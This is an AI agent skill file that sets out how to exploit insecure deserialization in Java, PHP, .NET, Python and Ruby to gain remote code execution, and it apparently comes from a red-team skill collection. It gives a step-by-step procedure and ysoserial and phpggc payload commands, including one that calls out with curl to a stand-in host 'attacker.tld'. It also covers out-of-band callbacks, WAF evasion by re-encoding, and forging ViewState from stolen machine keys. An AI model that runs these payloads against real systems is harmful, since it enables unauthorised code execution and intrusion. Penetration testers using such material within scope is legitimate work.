---
name: insecure-deserialization
description: "Exploit Java, PHP, .NET, Python and Ruby deserialization."
version: 0.1.0
author: SnailSploit / Kai Aizen (original), Hermes Agent (rework)
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    upstream: https://github.com/SnailSploit/claude-red
    tags: [deserialization, gadget-chain, ysoserial, phpggc, web]
    related_skills: [sqli-testing, ssrf, request-smuggling]
---

# Insecure Deserialization

Recognize serialized data in transit, identify the sink, choose a gadget chain for the
library set, and land RCE within scope. Per-runtime chains and payload syntax in
`references/`.

## When to Use

- A cookie, body field, or token that starts with a magic value (`rO0AB`, `a:`, `O:`,
  `AAEAAAD`, base64 of any of those).
- Java `ObjectInputStream`, .NET `BinaryFormatter`/`TypeNameHandling`, PHP `unserialize`,
  Python `pickle`, Ruby `Marshal.load`, or a `ViewState`.
- Framework stacks where a known chain exists (Spring, Laravel, Symfony, Monolog).

Don't use for plain JWT tampering where no object graph is involved, or for XML where the
bug is XXE rather than an object sink.

## Prerequisites

- `ysoserial`, `ysoserial.net`, `phpggc`, and the matching runtime to sign or encode output.
- The library versions. Chains are version-bound; guessing produces non-firing payloads.
- A receiver for out-of-band confirmation (DNS or HTTP), plus a serialized artifact from the
  app as a shape reference.

## Procedure

1. Capture a real serialized value and decode it. Criterion: magic bytes and structure
   identified, class names extracted.
2. Identify the sink and the runtime. Malformed input often reveals a stack trace with the
   class name. Criterion: sink function and library list written down.
3. Map the libraries to known chains (`ysoserial` for Java, `phpggc -l` for PHP vendors).
   Criterion: candidate chains with their exact version ranges.
4. Start with a DNS-only gadget (`URLDNS` on Java) to prove the sink fires before any RCE
   payload. Criterion: DNS hit.
5. Send the RCE chain with a command that calls back and does not rely on stdout.
   Criterion: callback with the command's effect visible.
6. If the WAF blocks, re-encode (base64, gzip, or the container the app expects) and re-test.
   Criterion: same effect through the filter.
7. Note bootstrapping constraints (signing keys, `ObjectInputFilter` allowlists, `.NET`
   binder) so the finding is reproducible. Criterion: assumptions recorded.

## Quick Reference

```
ysoserial.jar CommonsCollections5 'curl attacker.tld/x' > p.ser
java -jar ysoserial.jar URLDNS http://attacker.tld > dns.ser
phpggc -l | grep -i laravel
phpggc Laravel/RCE9 system 'id' -b
python3 -c 'import pickle,os,base64;print(base64.b64encode(pickle.dumps(...)))'
# ViewState: ysoserial.net -g TypeConfuseDelegate -f ObjectStateFormatter -o base64
```

## Pitfalls

- Chains are version-bound. A 3.1 CommonsCollections payload fails on 4.x, and vice versa.
- `URLDNS` proves the sink but never proves RCE; keep it as a gate, not the finding.
- Java `ObjectInputFilter` allowlists kill JDK-internal entry points; the chain has to start
  from an allowlisted class.
- .NET `BinaryFormatter` is often disabled; check `TypeNameHandling` on Json.NET first.
- PHP `phar://` deserializes on file operations, not only on `unserialize()` calls.
- A WAF that base64-decodes bodies will still see `rO0AB` after one decode; double encoding
  is usually needed.
- ViewState needs the machine key and a valid `__VIEWSTATEGENERATOR`; without both it fails
  before deserialising.
- ASP.NET ViewState enforces a MAC by default: a tampered value returns the page and silently
  drops the postback, which looks like success. Test by flipping the first base64 character
  with a valid `__EVENTVALIDATION` and checking whether the postback still does anything. To
  forge, the key has to be read first (`machineKey` in `machine.config`, or the
  `AutoGenKeys` registry key with local exec).

## Verification

- The DNS or HTTP callback arrives from the target's egress IP.
- For RCE, the command writes an observable artifact (a file, a callback with a unique path).
- Re-send the same payload after a fresh page load to prove it is not session-bound.

## References

_Read only the references the current step needs, one or two at a time._

| File | Topic |
|---|---|
| `references/01-recognition-signatures.md` | Magic values per runtime |
| `references/02-java-deserialization.md` | ysoserial chains |
| `references/03-php-deserialization.md` | phpggc chains |
| `references/04-net-deserialization.md` | .NET and ViewState |
| `references/05-python-deserialization.md` | pickle, YAML |
| `references/06-node-js-deserialization.md` | node-serialize |
| `references/07-ruby-deserialization.md` | Marshal, YAML |
| `references/08-modern-attack-vectors.md` | K8s, queues |
| `references/09-evasion-techniques.md` | WAF evasion |
| `references/10-detection-defender-view.md` | Detection |
| `references/11-engagement-cheatsheet.md` | Command sheet |
| `references/12-key-references.md` | External reading |
